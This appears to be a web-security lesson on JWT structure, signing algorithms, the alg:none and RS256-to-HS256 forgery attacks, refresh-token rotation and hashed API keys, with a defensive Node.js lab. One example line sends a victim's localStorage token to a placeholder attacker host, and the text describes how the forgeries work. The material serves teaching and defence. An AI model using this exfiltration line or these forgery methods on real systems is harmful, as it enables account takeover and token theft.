## Prerequisites and Learning Objectives

Before starting this lesson, make sure you have completed [Stateful Sessions, Cookies, and Opaque Bearer Tokens](/lesson/sessions-cookies-bearer-tokens) and [Identity, Trust, Password Hashing, and Salts](/lesson/identity-passwords-hashing).

By the end of this lesson, you will be able to:

- Dissect the exact wire format of a **JSON Web Token (JWT)** (`Header.Payload.Signature`) and explain why Base64URL encoding provides **zero confidentiality** (JWTs are signed, not encrypted).
- Compare symmetric **HMAC (`HS256`)** signatures against asymmetric **RSA (`RS256`)** and **Edwards-curve (`EdDSA`)** signatures in multi-service architectures.
- Explain real-world JWT vulnerabilities—especially **`alg: none` bypass**, **RS256-to-HS256 key confusion**, and missing `iss`/`aud`/`exp` validation—and how to eliminate them.
- Analyze the **stateless revocation dilemma** and design **short-lived access tokens paired with rotating refresh tokens and reuse detection**.
- Design production **machine-to-machine API keys** using a readable key prefix plus a hashed high-entropy secret.

---

## The Motivating Engineering Problem

Stateful database-backed sessions (from [Stateful Sessions, Cookies, and Opaque Bearer Tokens](/lesson/sessions-cookies-bearer-tokens)) are simple, secure, and immediately revocable. So why do so many modern systems also use **JSON Web Tokens (JWTs)** and **API keys**?

Consider two scenarios where a single shared session table hits architectural friction:

1. **Cross-service / federated verification.** Imagine an organization running 15 independent microservices—or an external Identity Provider (IdP) like Google or Auth0 issuing identity assertions to your API. If every microservice had to query the central `sessions` PostgreSQL database on every single request, that database would become a single point of failure and a tight coupling bottleneck across teams. What if a service could verify a token *locally using only cryptography*, without making a network round-trip to the auth database?
2. **Non-interactive machine-to-machine integrations.** A customer's CI/CD pipeline or nightly accounting script wants to upload PDFs to DocuFlow without simulating a human login form or juggling expiring 1-hour user sessions. They need a long-lived, scoped **API key** that can be inspected in logs by a safe prefix (`df_live_a1b2c3d4...`) and revoked cleanly from a dashboard.

Both JWTs and API keys solve real engineering problems—and both introduce catastrophic failure modes when engineers misunderstand what cryptography actually guarantees.

---

## Anatomy of a JSON Web Token (JWT)

A compact **JWS (JSON Web Signature)**—what everyone casually calls a JWT—is three **Base64URL-encoded** segments separated by dots (`.`):

```text
<base64url(Header)>.<base64url(Payload)>.<base64url(Signature)>
```

Let's inspect each segment:

1. **Header (JOSE Header):** JSON metadata declaring the token type and signing algorithm, plus an optional Key ID (`kid`) for key rotation:
   ```json
   {
     "alg": "HS256",
     "typ": "JWT",
     "kid": "key-2026-01"
   }
   ```
2. **Payload (Claims):** A JSON object containing standard registered claims and custom application claims:
   - `sub` (Subject): The user ID (`"usr_8f91c2"`).
   - `iss` (Issuer): Who minted the token (`"https://auth.docuflow.example"`).
   - `aud` (Audience): Which service is allowed to accept it (`"docuflow-api"`).
   - `iat` (Issued At): Unix timestamp in seconds when created.
   - `exp` (Expiration Time): Unix timestamp in seconds after which the token MUST be rejected.
   - `jti` (JWT ID): Unique token identifier for replay tracking or denylists.
3. **Signature:** A cryptographic MAC or digital signature computed over the exact ASCII bytes of `<base64url(Header)>.<base64url(Payload)>`:
   $$\text{Signature} = \text{Sign}(\text{key},\ \text{base64url}(\text{Header}) + \text{"."} + \text{base64url}(\text{Payload}))$$

### Critical Misconception: JWT Payloads Are NOT Encrypted!

Base64URL is an **encoding**, not encryption. Anyone who intercepts a JWT—a browser extension, a proxy, a client-side script, or someone glancing at a screenshot—can split the string on `.` and call `Buffer.from(payload, 'base64url').toString('utf8')` to read every single claim in plaintext.

- **What the signature guarantees:** **Integrity and authenticity.** Nobody without the signing key can modify `{"role": "reader"}` to `{"role": "admin"}` or extend `exp` without invalidating the signature.
- **What the signature does NOT guarantee:** **Confidentiality.** Never put passwords, social security numbers, secret keys, or sensitive PII inside a standard JWS payload.

---

## Symmetric (`HS256`) vs. Asymmetric (`RS256` / `EdDSA`) Signing

Choosing a signing algorithm is an architectural trust decision, not a random preference:

| Algorithm | Key Model | Who Can Mint Tokens? | Who Can Verify Tokens? | Best Fit |
| :--- | :--- | :--- | :--- | :--- |
| **`HS256` (HMAC-SHA256)** | Single shared secret key (at least 256 bits) | Anyone holding the shared secret | Anyone holding the shared secret | Single backend or tightly trusted internal service that both issues and verifies its own tokens. |
| **`RS256` (RSA-PKCS#1 v1.5 + SHA-256)** | Asymmetric private/public key pair | **Only** the Auth Server (holds private key) | Any service or third party (downloads public key via JWKS) | Microservices, OAuth 2.0 / OIDC identity providers, multi-team boundaries. |
| **`EdDSA` (Ed25519)** | Asymmetric private/public key pair (modern elliptic curve) | **Only** the Auth Server (holds private key) | Any service with the tiny 32-byte public key | Modern distributed systems needing fast verification and compact signatures. |

Why does asymmetric signing matter when you have 10 services? With `HS256`, every service that *verifies* tokens must possess the shared secret—which means if *any* read-only reporting service is compromised, the attacker steals the secret and can **forge admin tokens** for the billing service! With `RS256` or `EdDSA`, the reporting service only ever sees the **public key**. It can verify signatures, but it cannot forge a single token.

---

## Classic JWT Attacks and How to Defend Against Them

JWT libraries have a notorious history of authentication bypass vulnerabilities caused by trusting attacker-controlled header fields.

### 1. The `alg: "none"` Bypass
The JWT specification originally defined `"alg": "none"` for unsigned tokens. Vulnerable verifiers read `header.alg` straight from the incoming untrusted token, saw `"none"`, skipped signature verification entirely, and trusted the forged payload (`{"sub": "admin", "role": "admin"}`)!

**Defense:** Never let the incoming token dictate the verification algorithm. Pass an explicit, hardcoded allowlist to your verifier (e.g., `algorithms: ['EdDSA']` or `algorithms: ['HS256']`) and unconditionally reject `alg: "none"`.

### 2. Algorithm Confusion (`RS256` -> `HS256`)
Suppose an API expects `RS256` tokens and passes its RSA **public key** to a generic `verify(token, key)` function without pinning the algorithm. An attacker downloads the server's public key (which is public!), creates a forged payload with header `{"alg": "HS256"}`, and signs it with HMAC-SHA256 using the **RSA public key bytes as the HMAC secret**. A naive verifier reads `alg: "HS256"` from the header and calls `HMAC(publicKey, signingInput)`—which matches!

**Defense:** Pin the exact expected algorithm independently of the token header, and bind each `kid` (Key ID) in your key store to a single fixed algorithm.

### 3. Missing Claim Validation (`exp`, `iss`, `aud`)
Verifying only the signature is insufficient:
- Without checking `exp`, a leaked token remains valid forever.
- Without checking `aud` (Audience), a token minted for `billing-sandbox` can be replayed against `production-api` if they share an issuer.
- Without checking `iss` (Issuer), tokens from an untrusted tenant or staging environment may be accepted.

---

## The Stateless Revocation Dilemma and Refresh Token Rotation

Because a stateless JWT is verified purely via math without querying a database, you face a fundamental trade-off: **how do you log a user out or revoke a stolen JWT before `exp` expires?**

If you issue a 7-day stateless JWT and an employee is fired on Monday morning, that employee's JWT remains cryptographically valid until next Monday! You cannot "un-sign" math.

To restore revocation, engineers either:
1. Maintain a server-side denylist/blocklist of revoked `jti` values in Redis (which reintroduces a network lookup on every request—at which point a stateful opaque session is often simpler!), **or**
2. Use the **Short-Lived Access Token + Rotating Stateful Refresh Token** architecture:

```mermaid
sequenceDiagram
    participant Client
    participant Auth as "Auth Server + DB (refresh_tokens)"
    participant API as "Resource API (Stateless Verify)"

    Client->>Auth: "POST /login { email, password }"
    Auth-->>Client: "Access JWT (exp: 5 min) + Refresh Token R1 (stored hashed in DB)"

    Client->>API: "GET /documents + Bearer Access-JWT"
    API->>API: "Verify EdDSA signature + exp + iss + aud locally (no DB hit)"
    API-->>Client: "200 OK"

    Note over Client,API: "5 minutes pass — Access JWT expires"

    Client->>Auth: "POST /token/refresh { refreshToken: R1 }"
    Auth->>Auth: "Verify SHA-256(R1) is active, mark R1 as USED, mint R2"
    Auth-->>Client: "New Access JWT (5 min) + Refresh Token R2"

    Note over Client,Auth: "If stolen R1 is replayed later -> Reuse Detected! Revoke entire token family!"
```

### How Refresh Token Rotation with Reuse Detection Works
- **Access Token (JWT):** Short lifetime (5–15 minutes). Verified statelessly by API nodes. Exposure window if stolen or after revocation is strictly bounded to minutes.
- **Refresh Token (Opaque 256-bit random string):** Long lifetime (7–30 days), stored as a SHA-256 digest in PostgreSQL with a `family_id` and `used_at` timestamp.
- **Rotation:** Every time the client exchanges `R1` for a fresh Access JWT, the server atomically marks `R1` as consumed and issues `R2` in the same `family_id`.
- **Reuse Detection (The Theft Alarm):** Suppose an attacker steals `R1` while the legitimate user still holds `R1`. One of them refreshes first, consuming `R1` and receiving `R2`. Minutes later, the other presents the already-consumed `R1`. The Auth Server immediately detects that a *previously used* refresh token was replayed—proving theft—and **revokes the entire `family_id`**, forcing the legitimate user to re-authenticate and locking out the attacker.

### Honest Engineering Advice: When to Choose Stateful Sessions vs. JWTs
Do **not** default to JWTs just because they are popular. If your backend is a modular monolith (like DocuFlow) where every API instance already connects to PostgreSQL or Redis on every request anyway, **stateful opaque sessions are strictly simpler, smaller on the wire, and immediately revocable** with zero 5-minute revocation window. Reach for JWTs when you genuinely have federated identity (OIDC), independent microservices that must avoid auth-DB coupling, or edge/CDN token verification.

---

## Machine-to-Machine API Keys: Prefix + Hashed Secret

Human users log in interactively; automation scripts, CI pipelines, and partner webhooks authenticate with **API keys**. Designing API keys poorly leads to two painful problems:
- If you hash the entire key with `scrypt`, you cannot look it up by index in $O(\log N)$ without scanning every row in the table.
- If you store keys in plaintext so users can see them in the dashboard, a DB leak exposes every customer's integration credentials.

The industry-standard pattern (used by Stripe, GitHub, and modern SaaS platforms) splits every API key into **three parts**:

```text
df_live_7a9c1e2b_9f4d8e2c1a7b6f03e5d2c4b8a1f9e0d3c6b5a4f2e1d0c9b8
└─env──┘└prefix─┘└────────────────── 32-byte random secret ──────┘
```

1. **Environment Tag (`df_live_` or `df_test_`):** Makes leaked keys instantly recognizable to secret scanners (like GitHub Secret Scanning) and prevents accidentally running production keys in staging.
2. **Public Lookup Prefix (`7a9c1e2b`):** 8 random hex characters stored in **plaintext** as an indexed column (`key_prefix`) in PostgreSQL. Displayed in the UI (`df_live_7a9c1e2b...`) so admins can identify which key to revoke without ever revealing the secret again.
3. **High-Entropy Secret (256 bits):** Shown to the user **exactly once** on creation. The server stores only `SHA-256(fullApiKey)` (safe because the secret has 256 bits of random entropy) alongside `workspace_id`, `scopes` (`['documents:read']`), `expires_at`, and `revoked_at`.

Verification runs in $O(\log N)$:
1. Parse the prefix (`7a9c1e2b`).
2. `SELECT key_hash, workspace_id, scopes FROM api_keys WHERE key_prefix = $1 AND revoked_at IS NULL AND (expires_at IS NULL OR expires_at > now())`.
3. Compute `SHA-256(incomingFullKey)` and compare against `key_hash` using `crypto.timingSafeEqual`.

---

## Executable Local Experiment: JWT Signing, Algorithm-Confusion Defense, and Prefix-Indexed API Keys

Let's write a self-contained Node.js 24 script that implements Ed25519 (`EdDSA`) JWT signing and strict verification from scratch using `node:crypto`, demonstrates blocking `alg: none` and tampered payloads, and implements a complete prefix-indexed API key system.

**Filename:** `jwt-and-apikeys-lab.mjs`
**Dependencies:** Node.js 24 built-ins only (`node:crypto`, `node:assert/strict`)

```js
import {
  generateKeyPairSync,
  sign,
  verify,
  randomBytes,
  createHash,
  timingSafeEqual,
} from 'node:crypto';
import assert from 'node:assert/strict';

const b64urlEncode = (input) => Buffer.from(input).toString('base64url');
const b64urlDecodeJson = (segment) =>
  JSON.parse(Buffer.from(segment, 'base64url').toString('utf8'));

// --- Part 1: Asymmetric EdDSA (Ed25519) JWT Minting & Strict Verification ---
const { publicKey, privateKey } = generateKeyPairSync('ed25519');

function signEdDsaJwt(payload, keyId, ttlSeconds = 300) {
  const nowSec = Math.floor(Date.now() / 1000);
  const header = { alg: 'EdDSA', typ: 'JWT', kid: keyId };
  const claims = {
    ...payload,
    iat: nowSec,
    exp: nowSec + ttlSeconds,
  };
  const signingInput = `${b64urlEncode(JSON.stringify(header))}.${b64urlEncode(JSON.stringify(claims))}`;
  const signature = sign(null, Buffer.from(signingInput, 'utf8'), privateKey).toString('base64url');
  return `${signingInput}.${signature}`;
}

function verifyEdDsaJwt(token, { expectedIss, expectedAud, publicKeyByKid }) {
  const parts = token.split('.');
  if (parts.length !== 3) throw new Error('Malformed JWT');
  const [headerB64, payloadB64, sigB64] = parts;

  const header = b64urlDecodeJson(headerB64);
  // Pin algorithm strictly — never allow alg: "none" or HS256 downgrade
  if (header.alg !== 'EdDSA' || header.typ !== 'JWT') {
    throw new Error(`Rejected unsupported algorithm: ${header.alg}`);
  }
  const pubKey = publicKeyByKid.get(header.kid);
  if (!pubKey) throw new Error(`Unknown kid: ${header.kid}`);

  const signingInput = Buffer.from(`${headerB64}.${payloadB64}`, 'utf8');
  const signature = Buffer.from(sigB64, 'base64url');
  const validSig = verify(null, signingInput, pubKey, signature);
  if (!validSig) throw new Error('Invalid JWT signature');

  const claims = b64urlDecodeJson(payloadB64);
  const nowSec = Math.floor(Date.now() / 1000);
  if (typeof claims.exp !== 'number' || claims.exp <= nowSec) {
    throw new Error('JWT expired');
  }
  if (claims.iss !== expectedIss) throw new Error('Invalid issuer');
  if (claims.aud !== expectedAud) throw new Error('Invalid audience');

  return claims;
}

const keyRing = new Map([['ed-2026-01', publicKey]]);
const validJwt = signEdDsaJwt(
  { sub: 'usr_alice', iss: 'https://auth.docuflow.local', aud: 'docuflow-api', role: 'writer' },
  'ed-2026-01',
  300
);

console.log('Signed EdDSA JWT (first 50 chars):', validJwt.slice(0, 50) + '...');

// Prove payload is NOT encrypted — anyone can read it!
const decodedWithoutKey = b64urlDecodeJson(validJwt.split('.')[1]);
console.log('Decoded payload WITHOUT any secret key:', decodedWithoutKey);

// Verify valid JWT
const verified = verifyEdDsaJwt(validJwt, {
  expectedIss: 'https://auth.docuflow.local',
  expectedAud: 'docuflow-api',
  publicKeyByKid: keyRing,
});
assert.equal(verified.sub, 'usr_alice');
console.log('Verified EdDSA JWT subject:', verified.sub);

// Attack 1: alg: "none" bypass attempt
const forgedHeader = b64urlEncode(JSON.stringify({ alg: 'none', typ: 'JWT', kid: 'ed-2026-01' }));
const forgedPayload = b64urlEncode(
  JSON.stringify({ sub: 'usr_admin', iss: 'https://auth.docuflow.local', aud: 'docuflow-api', exp: 9999999999 })
);
const algNoneToken = `${forgedHeader}.${forgedPayload}.`;
assert.throws(
  () => verifyEdDsaJwt(algNoneToken, { expectedIss: 'https://auth.docuflow.local', expectedAud: 'docuflow-api', publicKeyByKid: keyRing }),
  /Rejected unsupported algorithm/
);
console.log('Attack 1 (alg: none) blocked cleanly.');

// Attack 2: Tampering with role claim while keeping original signature
const tamperedPayload = b64urlEncode(JSON.stringify({ ...decodedWithoutKey, role: 'admin' }));
const tamperedJwt = `${validJwt.split('.')[0]}.${tamperedPayload}.${validJwt.split('.')[2]}`;
assert.throws(
  () => verifyEdDsaJwt(tamperedJwt, { expectedIss: 'https://auth.docuflow.local', expectedAud: 'docuflow-api', publicKeyByKid: keyRing }),
  /Invalid JWT signature/
);
console.log('Attack 2 (payload tampering) blocked cleanly.');

// --- Part 2: Prefix-Indexed Machine-to-Machine API Keys ---
const apiKeyDb = new Map();

function createApiKey(workspaceId, scopes) {
  const prefix = randomBytes(4).toString('hex'); // 8 hex chars for indexed lookup
  const secretPart = randomBytes(32).toString('hex'); // 256 bits of entropy
  const fullKey = `df_live_${prefix}_${secretPart}`;
  const keyDigest = createHash('sha256').update(fullKey, 'utf8').digest();

  apiKeyDb.set(prefix, {
    prefix,
    keyDigest,
    workspaceId,
    scopes,
    revoked: false,
  });

  // Returned ONCE to the caller; never retrievable again
  return { fullKey, displayPrefix: `df_live_${prefix}` };
}

function authenticateApiKey(rawKey) {
  const match = /^df_live_([a-f0-9]{8})_[a-f0-9]{64}$/.exec(rawKey ?? '');
  if (!match) return null;
  const record = apiKeyDb.get(match[1]);
  if (!record || record.revoked) return null;

  const candidateDigest = createHash('sha256').update(rawKey, 'utf8').digest();
  if (!timingSafeEqual(candidateDigest, record.keyDigest)) return null;
  return { workspaceId: record.workspaceId, scopes: record.scopes };
}

const issued = createApiKey('ws_acme', ['documents:read', 'documents:write']);
console.log('Created API key display prefix:', issued.displayPrefix);
const authResult = authenticateApiKey(issued.fullKey);
assert.equal(authResult?.workspaceId, 'ws_acme');
console.log('Authenticated API key workspace:', authResult.workspaceId, 'scopes:', authResult.scopes);

// Corrupt 1 character in the secret portion
const badKey = issued.fullKey.slice(0, -1) + (issued.fullKey.endsWith('0') ? '1' : '0');
assert.equal(authenticateApiKey(badKey), null);
console.log('Tampered API key rejected cleanly.');
```

**Command:**

```bash
node jwt-and-apikeys-lab.mjs
```

**Expected Output:**

```text
Signed EdDSA JWT (first 50 chars): eyJhbGciOiJFZERTQSIsInR5cCI6IkpXVCIsImtpZCI6ImVkLT...
Decoded payload WITHOUT any secret key: {
  sub: 'usr_alice',
  iss: 'https://auth.docuflow.local',
  aud: 'docuflow-api',
  role: 'writer',
  iat: 1797864900,
  exp: 1797865200
}
Verified EdDSA JWT subject: usr_alice
Attack 1 (alg: none) blocked cleanly.
Attack 2 (payload tampering) blocked cleanly.
Created API key display prefix: df_live_4b81e902
Authenticated API key workspace: ws_acme scopes: [ 'documents:read', 'documents:write' ]
Tampered API key rejected cleanly.
```

---

## Common Mistakes and Production Failure Scenarios

1. **Storing long-lived JWTs in `localStorage` and calling it "secure".** Any XSS vulnerability on the page executes `fetch('https://evil.test?t=' + localStorage.getItem('jwt'))` and steals full account access. If a browser app uses access JWTs, keep the access token in JavaScript closure memory (lost on refresh) and store the rotating refresh token in an `HttpOnly`, `Secure`, `SameSite=Lax` cookie scoped to `/auth/refresh`.
2. **Using a weak HMAC secret (`JWT_SECRET="secret123"`).** Unlike server-side sessions, an attacker who captures *one* `HS256` JWT can run an **offline GPU brute-force attack** against `JWT_SECRET` using Hashcat—and once they crack the secret, they can forge admin tokens for every user in your system! Always generate at least 256 bits (`randomBytes(32)`) for HMAC keys or use asymmetric `EdDSA`/`RS256`.
3. **Treating JWTs as encrypted storage.** Teams routinely dump tenant secrets, internal database IDs, or email lists into JWT payloads only to discover third-party analytics tools or proxy logs captured the token and decoded every field.
4. **Shipping API keys without expiration or scope limits.** A single "god-mode" API key created in 2024 and pasted into a developer's CI pipeline becomes a permanent full-account backdoor. Always scope API keys to specific workspaces and capabilities (`documents:read` vs `documents:write`), record `last_used_at`, and support zero-downtime key rotation by allowing multiple active keys per workspace.
5. **Ignoring clock skew on `exp` and `nbf`.** In distributed systems, server clocks drift by seconds. Allow a small, bounded clock tolerance (e.g., 30 seconds) when verifying `nbf` (Not Before) and `exp`, and keep NTP synchronized across hosts.

---

## Exercises and Knowledge Checks

1. **Verify vs. Decrypt:** A colleague suggests putting a user's AWS S3 temporary secret inside a signed `RS256` JWT so the frontend can pass it back later. Why is this a severe vulnerability even though the JWT uses strong RSA-2048 cryptography?
2. **Refresh Token Reuse Lab:** Extend `jwt-and-apikeys-lab.mjs` with an in-memory `RefreshTokenStore` supporting `familyId` and `used: boolean`. Write a test proving that if a rotated token `R1` is submitted a *second* time, both `R1` and its successor `R2` are immediately revoked.
3. **Key Rotation Design:** Suppose your Auth Server rotates its `EdDSA` signing key from `ed-2026-01` to `ed-2026-02`. In what exact order must you (a) publish the new public key to verifiers, (b) start signing new tokens with `ed-2026-02`, and (c) remove `ed-2026-01` from verifiers so zero in-flight requests fail?
4. **API Key Auditability:** Why is storing `key_prefix` in plaintext safe for lookup and audit logs, whereas storing the full `df_live_...` key in plaintext is dangerous?

---

## References and Further Reading

- [RFC 7519: JSON Web Token (JWT)](https://datatracker.ietf.org/doc/html/rfc7519)
- [RFC 8725: JSON Web Token Best Current Practices](https://datatracker.ietf.org/doc/html/rfc8725)
- [OWASP JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- [The Copenhagen Book](https://thecopenhagenbook.com/)
